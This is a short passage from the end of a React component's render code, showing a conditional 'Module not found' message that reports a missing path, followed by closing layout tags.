              <h2 className="owl-title">Module not found</h2>
              <p className="owl-text">{path} does not exist.</p>
            </div>
          ) : null}
        </main>
      </div>
    </div>
  );
}
